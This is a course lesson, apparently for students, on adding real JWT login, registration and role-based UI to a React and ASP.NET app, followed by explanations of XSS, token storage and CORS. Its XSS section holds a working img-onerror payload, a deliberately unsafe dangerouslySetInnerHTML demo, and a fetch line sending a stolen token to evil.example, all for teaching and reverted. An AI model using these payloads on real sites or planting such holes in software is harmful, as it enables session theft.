# Authentication 2: frontend

Open the React app and log in the way we've done since the React lessons: any name, any password. The doorman lets you in, as always.

But now the products page says "Request failed with status 401". Since last lesson the API wants a token on every request, and our doorman doesn't know what a token is.

Let's fire him and do the login properly in the frontend.

This is what we'll do:

1. Let the login page ask the API if the password is correct.
2. Send the token along with every request.
3. Add a page where a new user can register.
4. Use the role in the UI, so a member doesn't get a delete button.

That's the building part, and it's not much code, because we've prepared the frontend for this. After that, we'll go full circle and finish the course with some final stuff about the browser: where we keep the token and who else can get to it, and what that CORS error was about.

## What changes this lesson

```
infwad-project/
  Catalog.Api/
    Dtos/
      AuthDtos.cs               (the login also answers who logged in)
    Services/
      AuthService.cs            (same)
  ClientApp/
    src/
      api/
        auth.ts                 (new: login and register)
        http.ts                 (the token on every request)
        products.ts             (uses apiFetch)
        categories.ts           (uses apiFetch)
      auth/
        AuthContext.tsx         (asks the API)
        LoginPage.tsx           (waits for the answer)
        RegisterPage.tsx        (new, and you write it)
      features/products/
        ProductCard.tsx         (the delete button is for managers)
        useProducts.ts          (one line)
      hooks/
        useFetch.ts             (one line)
      types/
        User.ts                 (new)
      App.tsx                   (one more route)
```

Almost all of it in the frontend. Keep the frontend and the backend running for the whole lesson, the backend with `dotnet watch`.

> 🎓 Before starting, check the backend: send `Login` and then `Get all products` from `Catalog.Api/products.rest`. A `200` with the products means it's ready.

## 1. A real login

> 🎓 If the React app still shows a name in the nav, click "Log out". (The mock saved a `user` in localStorage, and it doesn't look like what the new code expects.)

### What the login answers

Ok, let's first look at what the API answers when we log in.

> 🎓 In `Catalog.Api/auth.rest`, send `Login` and look at the response.

A token, and nothing else. But the frontend needs to know a bit more: the username, to show it in the nav, and the role, to decide which buttons to show.

Both are inside the token (you saw them on jwt.io), so the frontend _could_ decode the token itself. It's simpler to let the API send them as normal JSON, next to the token.

> 🎓 In `Catalog.Api/Dtos/AuthDtos.cs`, add a `UserDto`, and give `AuthResponseDto` a `User`:

```csharp
public record UserDto
{
    public int Id { get; init; }
    public string Username { get; init; } = string.Empty;
    public string Role { get; init; } = string.Empty;
}

public record AuthResponseDto
{
    public string Token { get; init; } = string.Empty;
    public UserDto User { get; init; } = null!;
}
```

> 🎓 In `Catalog.Api/Services/AuthService.cs`, change the `return` at the end of `LoginAsync`:

```csharp
return new AuthResponseDto
{
    Token = _tokens.CreateToken(user),
    User = new UserDto { Id = user.Id, Username = user.Username, Role = user.Role }
};
```

Note: there's a `Role` in a DTO now, but only in a response. The server tells us what our role is. We still cannot tell the server.

> 🎓 Let the backend restart, and send `Login` again:

```json
{
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "user": {
    "id": 3,
    "username": "gollem",
    "role": "member"
  }
}
```

The token is for the API: we send it back with every request. The user is for the frontend.

### The user type

The mock had its own small `User` type inside `AuthContext.tsx`, with only a username. The real one gets a file in `types/`, like `Product` and `Category`.

> 🎓 Create `ClientApp/src/types/User.ts`:

```ts
export type User = {
  id: number;
  username: string;
  role: string;
};
```

### The frontend's auth api module

We've been making one frontend api module per backend controller, so `AuthController` gets `api/auth.ts`.

> 🎓 Create `api/auth.ts`:

```ts
import type { User } from "../types/User";
import { baseUrl, errorFromResponse } from "./http";

export type LoginResult = {
  token: string;
  user: User;
};

export async function login(
  username: string,
  password: string,
): Promise<LoginResult> {
  const response = await fetch(`${baseUrl}/api/auth/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ username, password }),
  });
  if (!response.ok) {
    throw await errorFromResponse(response);
  }
  return response.json();
}

export async function register(
  username: string,
  password: string,
): Promise<void> {
  const response = await fetch(`${baseUrl}/api/auth/register`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ username, password }),
  });
  if (!response.ok) {
    throw await errorFromResponse(response);
  }
}
```

It works like this:

- `LoginResult` is what a successful login gives us. The JSON from the server already has this shape, so there's no mapper, like in `api/categories.ts`.
- `login` is a `POST` with a JSON body, like `create` in `api/products.ts`. When the password is wrong, the API answers `401` with a sentence, and `errorFromResponse` turns that into an `Error` we can show.
- `register` returns nothing. The API answers `204 No Content`, so there's no body to read, like in `remove`.

### The provider

Now we replace the mock itself. `AuthProvider` still keeps the user, and still gives `login` and `logout` to the rest of the app. But from now on, `login` asks the api module.

> 🎓 Replace everything in `auth/AuthContext.tsx`:

```tsx
import { createContext, useContext, useState, type ReactNode } from "react";
import type { User } from "../types/User";
import * as authApi from "../api/auth";

type AuthContextValue = {
  user: User | null;
  login: (username: string, password: string) => Promise<void>;
  register: (username: string, password: string) => Promise<void>;
  logout: () => void;
};

const AuthContext = createContext<AuthContextValue | null>(null);

export function AuthProvider({ children }: { children: ReactNode }) {
  const [user, setUser] = useState<User | null>(() => {
    const saved = localStorage.getItem("user");
    return saved ? JSON.parse(saved) : null;
  });

  async function login(username: string, password: string) {
    const result = await authApi.login(username, password);
    localStorage.setItem("token", result.token);
    localStorage.setItem("user", JSON.stringify(result.user));
    setUser(result.user);
  }

  function logout() {
    localStorage.removeItem("token");
    localStorage.removeItem("user");
    setUser(null);
  }

  return (
    <AuthContext.Provider
      value={{ user, login, register: authApi.register, logout }}
    >
      {children}
    </AuthContext.Provider>
  );
}

export function useAuth() {
  const context = useContext(AuthContext);
  if (context === null) {
    throw new Error("useAuth must be used inside an AuthProvider");
  }
  return context;
}
```

About the new stuff:

- `login` calls `authApi.login`. If the API refuses, that call throws, and the three lines below it never run. The frontend doesn't decide anymore who gets in.
- `localStorage.setItem("token", ...)` and `localStorage.setItem("user", ...)` save the two parts of the answer, so a refresh doesn't log us out. The mock did the same thing with one entry.
- `logout` removes both and clears the state. The API keeps no list of who is logged in, so there's nothing to tell it. _Logging out is the browser forgetting the token._
- `register` is the api function, passed on as it is. Registering doesn't change who is logged in, so the provider has nothing to add.

The rest of the app still gets `user`, `login` and `logout` from `useAuth()`, so `Layout` and `ProtectedRoute` work as they did. `register` is the one addition.

### The login page

We already have a login page: `auth/LoginPage.tsx`, the one we made for the mock. We keep it, and only change its `handleSubmit`. `login` returns a promise now, and it throws when the API says no, so the page has to wait for it and catch the error.

To get the message out of that error we need the `err instanceof Error` check, and we already wrote that line twice (in `useFetch` and in `runSave`). This would be the third copy. Remember the rule of three? It's time to give that line its own function to prevent bad code smell.

> 🎓 Add this to `api/http.ts`, below `errorFromResponse`:

```ts
export function errorMessage(err: unknown, fallback: string): string {
  return err instanceof Error ? err.message : fallback;
}
```

> 🎓 In `auth/LoginPage.tsx`, import it, and replace `handleSubmit`:

```tsx
import { errorMessage } from "../api/http";
```

```tsx
async function handleSubmit(event: SubmitEvent) {
  event.preventDefault();
  try {
    await login(username, password);
    navigate("/products");
  } catch (err) {
    setError(errorMessage(err, "Could not log in."));
  }
}
```

The page doesn't check anything itself anymore. It waits for `login`, and when that fails it shows what the API had to say.

> 🎓 Let's test it! Log in as `gandalf` with the password `friend`.

"Invalid username or password." That's the sentence from `AuthService`, shown by our login page.

> 🎓 Now use his real password, `youshallnotpass`.

We're in, and the nav says "Log out (gandalf)". But the products page still says "Request failed with status 401", so I guess we're not done yet.

> 🎓 Open DevTools, go to the Application tab (Storage in Firefox), and look at Local Storage.

Two entries: `token` and `user`. So the login worked. We have a token, and nothing is sending it. That's the next job.

## 2. The token on every request

The API wants the token in an `Authorization` header on every request, the same header we added to the `.rest` files last lesson. Every request this app sends is made in an api module, so that's the only place that has to know about it. We write the token logic once, in `api/http.ts`, and let the api modules use it.

> 🎓 Add `apiFetch` to `api/http.ts`:

```ts
export async function apiFetch(
  url: string,
  options: RequestInit = {},
): Promise<Response> {
  const headers = new Headers(options.headers);
  const token = localStorage.getItem("token");
  if (token) {
    headers.set("Authorization", `Bearer ${token}`);
  }

  const response = await fetch(url, { ...options, headers });

  if (response.status === 401) {
    localStorage.removeItem("token");
    localStorage.removeItem("user");
    window.location.href = "/login";
  }

  return response;
}
```

Let's go over it:

- `apiFetch` takes the same two things as `fetch` (a URL and the options) and gives back the same response, so an api module can use it in every place where it used `fetch`. (`RequestInit` is TypeScript's name for the options object of `fetch`.)
- `new Headers(options.headers)` starts with the headers the caller already gave, like the `Content-Type` on a `POST`.
- `localStorage.getItem("token")` reads the token that `login` saved. If there is one, `headers.set` adds it as `Authorization: Bearer ...`.
- `response.status === 401` means the API didn't accept the token. It can be missing, older than an hour, or damaged. In all three cases we do the same: forget the login and go to the login page.
- `window.location.href = "/login"` goes there with a full page load. The app starts again, finds nothing in localStorage, and we're logged out.

> 🎓 In `api/products.ts`, change the five `fetch(` calls into `apiFetch(`, and add `apiFetch` to the import from `./http`. Then do the same for the one call in `api/categories.ts`.

```ts
import { apiFetch, baseUrl, errorFromResponse } from "./http";
```

Note: `api/auth.ts` keeps the normal `fetch`. A `401` from the login means a wrong password, and that should show a message, not send us to the login page.

> 🎓 Reload the app.

The products are back!

> 🎓 Open the Network tab, reload, click the `products` request and look at its Request Headers.

There it is: `Authorization: Bearer eyJ...`, on a request that `ProductsPage` asked for without knowing anything about tokens.

We changed three files in the `api` folder. No page, no component and no hook had to change. That's why we kept `fetch` out of the components!

### A token that stops working

A token lasts an hour. Let's not wait for that.

> 🎓 In DevTools, go back to Local Storage, double-click the value of `token`, change a few characters in the middle and press Enter. Then reload the products page.

We're on the login page, and the nav says "Log in". The API refused the damaged token with a `401`, and `apiFetch` removed the login. The same thing happens when a token gets too old. So after an hour of working on your project, this is what you'll see. Just log in again.

> 🎓 Log in as `gandalf` again. Then use `errorMessage` in the two older places as well. In `hooks/useFetch.ts`, the `setError` line in the `catch` becomes:

```ts
setError(errorMessage(err, "Could not load data."));
```

> 🎓 And in `features/products/useProducts.ts`, the `setSaveError` line in the `catch` of `runSave` becomes:

```ts
setSaveError(errorMessage(err, fallback));
```

Both files need the import (from `"../api/http"` in the hook, from `"../../api/http"` in `useProducts`).

> 🎓 Reload, add a product, delete it again. Everything still works? Great!

## 3. Registering

We added a register endpoint to the API in the previous lesson, and the provider already hands out `register`. What's missing is a page.

> 🎓 Write `auth/RegisterPage.tsx` yourself. It's `LoginPage` with three differences: it gets `register` from `useAuth()` instead of `login`, after a successful register it goes to `/login`, and the heading and the button say "Register".
>
> <details>
> <summary>👀 After you're done, click here to see the answer.</summary>
>
> ```tsx
> import { useState } from "react";
> import type { SubmitEvent } from "react";
> import { useNavigate } from "react-router";
> import { errorMessage } from "../api/http";
> import { useAuth } from "./AuthContext";
>
> export function RegisterPage() {
>   const { register } = useAuth();
>   const navigate = useNavigate();
>   const [username, setUsername] = useState("");
>   const [password, setPassword] = useState("");
>   const [error, setError] = useState<string | null>(null);
>
>   async function handleSubmit(event: SubmitEvent) {
>     event.preventDefault();
>     try {
>       await register(username, password);
>       navigate("/login");
>     } catch (err) {
>       setError(errorMessage(err, "Could not register."));
>     }
>   }
>
>   return (
>     <div>
>       <h1>Register</h1>
>       <form onSubmit={handleSubmit}>
>         <input
>           value={username}
>           onChange={(e) => setUsername(e.target.value)}
>           placeholder="Username"
>         />
>         <input
>           type="password"
>           value={password}
>           onChange={(e) => setPassword(e.target.value)}
>           placeholder="Password"
>         />
>         <button type="submit">Register</button>
>       </form>
>       {error && <p>{error}</p>}
>     </div>
>   );
> }
> ```
>
> </details>

> 🎓 Give the page a route in `App.tsx`, below the login route:

```tsx
import { RegisterPage } from "./auth/RegisterPage";
```

```tsx
<Route path="register" element={<RegisterPage />} />
```

> 🎓 And link to it from `auth/LoginPage.tsx`. Add `Link` to the `react-router` import, and put this below the line that shows the error:

```tsx
<p>
  No account yet? <Link to="/register">Register</Link>
</p>
```

> 🎓 Log out and try it. Register `merry` with the password `pip`.

```
The field Password must be a string with a minimum length of 8 and a maximum length of 100.
```

We didn't write that rule in the form. It's the annotation on `RegisterUserDto`, and the message reaches the page the same way the product form's validation errors do.

> 🎓 Now register `frodo` with the password `mushrooms`: "That username is taken." Then `merry` with `mushrooms`: we land on the login page. Log in as `merry`.

It works! A new user, registered from the browser.

## 4. The role in the UI

The API lets everybody who is logged in read, add and edit products. Only a manager may delete one. The UI doesn't know that yet.

> 🎓 Log in as `gollem` (password `precioussssss`), the member we registered last lesson. Click Delete on a product.

"Request failed with status 403" appears next to the form, and the product is still there. The API did its job. But a button that can never work is not very friendly. The frontend knows the role (it came with the login), so let's use it.

> 🎓 In `features/products/ProductCard.tsx`, import `useAuth`, ask it for the user at the top of the component, and wrap the Delete button:

```tsx
import { useAuth } from "../../auth/AuthContext";
```

```tsx
const { user } = useAuth();
```

```tsx
{user?.role === "manager" && (
  <button onClick={() => onDelete(product.id)}>Delete</button>
)}
```

`user?.role === "manager" && ...` renders the button only when there is a user and that user is a manager. The card asks `useAuth()` itself, so the page and the list don't have to pass anything down.

> 🎓 Look at the list as `gollem`: no Delete buttons. Log out and log in as `gandalf`: there they are, and they work.

### Hiding a button is not security

Remember what we did to the mock at the end of the React lessons? We opened localStorage and saw that the whole "login" was an object that anybody could edit. Let's try that again.

> 🎓 Log in as `gollem` again. In DevTools, Local Storage, double-click the value of `user`, change `"role":"member"` into `"role":"manager"`, press Enter and reload the page.

Now `gollem` has Delete buttons! Click one.

"Request failed with status 403". The product is still there.

He could change what his browser shows him, because it's his browser. He can edit localStorage, he can change our JavaScript while it runs, and he can skip the frontend completely and send requests from a `.rest` file. What he cannot do is change the role inside the token, because then the signature doesn't match anymore. And the token is the only thing the API looks at.

_Every rule about who may do what is checked on the server._

The frontend only decides what to show. Hiding the button is nice for honest users, who don't have to click on things that won't work. It doesn't stop anybody else.

> 🎓 Log out. (That also removes the edited `user`.)

In your project, most rules are not "only the role" but "the owner, or the role". On the UI side that takes the same two facts the backend used last lesson, which is why the `id` comes along with the login:

```tsx
// Not part of our build: the catalog has no records with an owner.
const mayChange = item.ownerId === user?.id || user?.role === "manager";
```

## 5. Where to keep the token

In October 2005, a nineteen-year-old called Samy Kamkar put some JavaScript in his own profile on MySpace, the biggest social network of that time. MySpace let people decorate their profile with HTML and tried to filter out scripts, but Samy found a way around the filter.

From then on, everybody who looked at his profile ran his code without knowing it. The code added Samy as a friend, put the line "but most of all, samy is my hero" on the visitor's own profile, and copied itself to that profile too. So everybody who looked at _that_ profile got it as well.

Within 20 hours he had more than a million friends, and MySpace had to take the site offline to clean up.

(The judge was less impressed: 90 days of community service and three years of probation with a ban from the internet. For a nineteen-year-old hacker, that last one was probably the worst. But don't feel too sorry for him: today he's a well-known security researcher, and the security company he co-founded was bought by Motorola.)

This is called _cross-site scripting_, or XSS: an attacker gets their own JavaScript to run inside somebody else's page. A script inside a page can do everything that page can do, _and it's run as the user who is logged in_.

### Trying it on our own app

This is important for us because of this line in `apiFetch`:

```ts
const token = localStorage.getItem("token");
```

Our own code gets the token with one line. So can any other script that manages to run in our page.

> 🎓 Log in as `frodo` (password `secondbreakfast`) and add a product with this name (price 1, any category):

```
<img src=x onerror="alert(localStorage.getItem('token'))">
```

It shows up in the list exactly as you typed it, as text. React does that for us: whatever we put between `{` and `}` is shown as text, and never read as HTML. That prevents most XSS.

Now let's see what React is protecting us from.

> 🎓 In `features/products/ProductCard.tsx`, temporarily replace the whole `<h3>` (the one with the link in it) with this line:

```tsx
<h3 dangerouslySetInnerHTML={{ __html: product.name }} />
```

An alert, with your token in it. `dangerouslySetInnerHTML` tells React to put a string into the page as HTML, so our product name became an `<img>`. That image doesn't exist, so the browser ran its `onerror`, and that code could read our localStorage.

An attacker wouldn't show an alert. They would send the token to a server of their own:

```js
// What an attacker would put in the onerror.
fetch("https://evil.example/?token=" + localStorage.getItem("token"));
```

Every user who opens the products page would hand over their token without seeing anything happen. With that stolen token, the attacker can now act as that user, for as long as the token lasts.

> 🎓 Put the `<h3>` back the way it was, with the link. Then log in as `gandalf` and delete that product.

### What to do about it

First: your own code. **Text that came from a user never goes into the page as HTML.** In React that means you should never use `dangerouslySetInnerHTML` (the name alone should make you think twice, right?), or `innerHTML` (demonstrated in the fundamentals lessons).

Second: the token. Every script in the page can read localStorage, so one XSS hole is enough to lose the token of every user who visits.

There is an alternative: the server can put the token in a cookie with the `HttpOnly` flag. The browser then sends it along by itself, and no JavaScript can read it, not even ours.

That sounds like the better choice, but cookies have a problem of their own. The browser can also send them along when _another_ website starts the request. That's a different attack (cross-site request forgery, or CSRF), and it needs its own defences. And a script that got into your page can still send requests as the user, cookie or not. So neither choice makes XSS harmless.

In this course we keep the token in localStorage, because it's the simplest to build. Our tokens only live for an hour, which limits the damage. Now you know what it costs, and what the alternative is.

(This goes for everything else in the frontend too. A key or a password in frontend code, or in a `VITE_` variable, can be read by every visitor. Secrets should be stored on the server.)

## 6. CORS, explained

Remember the red error in the console, the first time the React app asked the API for products? "...has been blocked by CORS policy". We added a few lines to `Program.cs` and moved on. Now we can look at what happened there.

### The same-origin policy

XSS is somebody else's script inside your page. The browser also has to deal with the opposite: a script in _another_ page that tries to reach your server.

Say you're logged in at your bank in one tab, and in another tab you open a page with cat pictures. The JavaScript of that page quietly asks your bank for your account data. The request comes from your browser, with the bank's cookies on it, so to the bank it looks like you, and the bank answers. If the cat page could read that answer, it would have your account data.

Let that sink in for a moment.

Luckily, browsers have had a rule against that since Netscape Navigator 2, in 1995. It's called the _same-origin policy_: a script may only read answers from its own _origin_. An origin is the scheme, the host and the port together, so `http://localhost:5173` (our React app) and `http://localhost:5088` (our API) are two different origins.

### What CORS adds

For us, that rule is too strict, because our React app has to read the API's answers. CORS (cross-origin resource sharing) is the way around it: a server can tell the browser which other origins may read its answers. It does that with a header on the response.

> 🎓 In the Network tab, click the `products` request again, and this time look at its Response Headers.

```
Access-Control-Allow-Origin: http://localhost:5173
```

That's being done by the `WithOrigins(frontendUrl)` in our `Program.cs`! The browser compares it with the origin of the page, and only when the two match does our code get to see the response.

Note that the browser is the one that checks this, not the API. That's why the `.rest` files never had a CORS problem: the REST Client is not a browser, so nobody checks.

So: _CORS is not a lock on your API._

It protects people who use a browser against other websites. Against somebody with a `.rest` file it does nothing. It doesn't have to, because that's the job of `[Authorize]`.

Reminder from the lesson where we added the CORS policy: Never use `AllowAnyOrigin()`, the "fix" you can find online to "solve" your CORS error. It makes your API answer every website with "yes, you may read this". Our API is meant for one frontend, so we name that one origin.

### The preflight

Sometimes the browser asks before it sends. A plain `GET` is just sent, and the header decides if the answer may be read. But for a `PUT` or a `DELETE`, for a JSON body, or for an extra header like our `Authorization`, the browser first sends a small request of its own, with the method `OPTIONS`. It asks something like: may `http://localhost:5173` send a `DELETE` with an authorization header? That's the _preflight_. Only when the API says yes does the real request go out.

> 🎓 Clear the Network tab and reload the products page. Next to the `GET` for `products` there's a second row with the same name. That's the preflight: Chrome shows `preflight` in the Type column, Firefox shows `OPTIONS` as the method.

After our changes to the code in this lesson, we send a token with everything, so every request to the API gets a preflight. (The browser remembers the answer for a few seconds, so you won't see one on every click.)

This is also why `app.UseCors()` comes before `app.UseAuthentication()` in `Program.cs`:

- A preflight never carries a token, so it has to be answered before anybody asks for one.
- A `401` needs the CORS header as well. Without it the browser would hide the `401` from our code, and we'd be looking at a CORS error while the problem is an old token.

## 7. Before this goes on the internet

Everything we built runs on `localhost`. A few shortcuts are fine there, **but nowhere else**. We won't fix them today, but you should know what's missing if you care about the security of the stuff you will build in the future:

- HTTPS. Our requests go over plain `http`, so anybody on the same network (the wifi at school, or in the train) can read the password at the login and the token on every request after it. An app on the internet only uses `https`.
- The signing key. Ours is in `appsettings.json`, and that file is in git. Everybody who can read the repository can sign their own tokens, with any role they like. A key for production is long and random, and it comes from outside the code: an environment variable on the server, or `dotnet user-secrets` on your own machine.
- Issuer and audience. We switched both checks off in `Program.cs` (`ValidateIssuer` and `ValidateAudience`). They say who made a token and who it's meant for, and they start to matter when more than one service makes or accepts tokens.
- Refresh tokens. With us, an hour after logging in you log in again. Most applications also give out a second token that lives much longer and is only used to get a new short one. The user stays logged in, and the server keeps a list of those tokens, so it can cancel one.
- A limit on login attempts. Nothing currently stops a script from trying passwords on our login, one after the other. Most applications count the attempts and block for a while.

## 8. The whole flow

Here's everything from the last two lessons in one picture.

```mermaid
sequenceDiagram
    participant R as React app
    participant A as API

    Note over R: LoginPage sends username and password
    R->>A: POST api/auth/login
    Note over A: AuthService finds the user and checks<br/>the password against the hash
    Note over A: TokenService signs id, name and role<br/>with the key
    A-->>R: 200, with the token and the user
    Note over R: AuthContext saves both in localStorage<br/>user.role decides what the UI shows

    Note over R: apiFetch adds the token<br/>(Authorization: Bearer ...)
    R->>A: GET api/products
    Note over A: UseAuthentication checks the signature<br/>and the expiry (if wrong: 401)
    Note over A: UseAuthorization checks [Authorize]<br/>and the role (if not allowed: 403)
    Note over A: controller, service, repository
    A-->>R: 200, with the products
    Note over R: the page shows the products
```

And when the API answers `401`, `apiFetch` forgets the login.

Make sure you can explain this picture to a teammate without looking at the code: what happens at every step, and what goes wrong when a step is left out.

### The mistakes to avoid

These are the security mistakes we talked about in this course, and what we do about each of them:

| The mistake | What can go wrong | What we do |
| --- | --- | --- |
| Putting input into a SQL string | SQL injection: the input runs as a query | Entity Framework sends input as parameters |
| Storing passwords as text | One leak gives away every password | bcrypt hash: slow, and a different salt for every user |
| Saying which half of a login was wrong | An attacker learns which usernames exist | One message for both |
| Believing the frontend | Anybody can edit localStorage, or skip the UI | Every rule is checked on the server, with the token |
| Putting user text into the page as HTML | XSS: their script runs as your user and takes the token | React's `{ }`, no `dangerouslySetInnerHTML`, tokens that don't live long |
| `AllowAnyOrigin()` | Every website may read your API through a visitor's browser | Name the one origin |
| Secrets in the frontend or in git | Everybody can read them | Secrets live on the server, outside the code |

## The final check

> 🎓 Stop both the frontend and the backend, then go through this list in order:

1. Start the backend, start the frontend, two terminals.
2. Open `/products` without being logged in: the login page.
3. Log in with a wrong password: the API's sentence, and you stay on the page.
4. Log in as `frodo`: the products load, and there's no Delete button anywhere.
5. Add a product and edit one: both work for a member.
6. Refresh: still logged in.
7. Log out, log in as `gandalf`: Delete buttons, and they work.
8. Register a new user and log in as that user.
9. Damage the token in Local Storage and reload `/products`: the login page again, and the nav says "Log in".
10. Search the whole of `ClientApp/src` for `localStorage`: two files, `api/http.ts` and `auth/AuthContext.tsx`. No page and no component knows where the token is kept.

## The end

Yesss! You've made it, congrats! The catalog has a real login now, and you know enough about authentication and authorization to prevent common security mistakes.

This is our whole app now:

```mermaid
flowchart TB
    subgraph browser [In the browser]
        html["HTML and CSS<br/>(what the user sees)"]
        comp["components<br/>(render, handle events)"]
        hooks["hooks<br/>(the logic and the state)"]
        api["api modules<br/>(talk to the server)"]
        html --> comp --> hooks --> api
    end

    subgraph server [On the server]
        mw["middleware<br/>(errors, CORS, who is this, allow this)"]
        ctrl["controllers<br/>(handle HTTP)"]
        svc["services<br/>(the logic and the rules)"]
        repo["repositories<br/>(talk to the database)"]
        ef["Entity Framework<br/>(tables and relationships)"]
        db[(SQLite)]
        mw --> ctrl --> svc --> repo --> ef --> db
    end

    api -- "HTTP: JSON, status codes, CORS, a token" --> mw

    classDef start stroke-width:3px
    class html start
```

A few months ago, that first box was all we had: one HTML file, opened in the browser straight from the disk. Since then, we've built every other box by hand.

Remember what I said at the start of the course? Frameworks come and go. The fundamentals don't. HTML and CSS are still the first box.

And look at the picture again. Many of the things in it have something older underneath:

- Under the React components there's still the DOM: find an element, listen for an event, change an element.
- Under the api modules there's `fetch` and HTTP.
- Under Entity Framework there's SQL.
- Under the token there's a hash.

One day, React or ASP.NET will be replaced by the next new thing. The DOM, HTTP and SQL will still be there, and you already know them. So you won't have to start from zero. You only have to learn the new layer on top.

## Resources

- OWASP, "Cross Site Scripting Prevention Cheat Sheet". What XSS is and the rules that prevent it, for more situations than the one we tried. https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- Samy Kamkar's own explanation of the MySpace worm, trick by trick. https://samy.pl/myspace/tech.html
- MDN, "Cross-Origin Resource Sharing (CORS)". The same-origin policy, the headers and the preflight, with the requests written out. https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS
- Microsoft's docs on CORS in ASP.NET Core, for `WithOrigins`, the middleware order, and what the other policy options do. https://learn.microsoft.com/aspnet/core/security/cors
- Microsoft's docs on keeping secrets out of your code during development, with `dotnet user-secrets`. https://learn.microsoft.com/aspnet/core/security/app-secrets

## Applying this to your project

Using the examples from both of these auth lessons, work with your team to implement this in your project: `api/auth.ts`, the provider, the login page, a register page, and `apiFetch` in `api/http.ts`. Your `User` type gets everything your mock `User` had (the role, and a second mark if your case has one), and the login's answer has to send it. The hardcoded list of mock members can go once the seeded users can log in.

Then each of you does your own module. Change the `fetch(` calls in your own api modules into the newly created `apiFetch(`. Go through your own pages with your module's rules next to you, and hide what the signed-in user may not do: the things only the role may do, and the things only the owner (or the role) may do. Check every rule from both sides: the button is gone in the UI, and the request is refused when you send it from your `.rest` file as the wrong user.

Then practise explaining it. Take the picture from section eight, and let each of you explain it to the team once, with a rule from your own module as the example.

This was the last lesson. Go through the `Applying this to your project` sections of the earlier lessons again with your own module next to them, and finish what's still open. Then read "Deliverables and presentation" in the case rules again.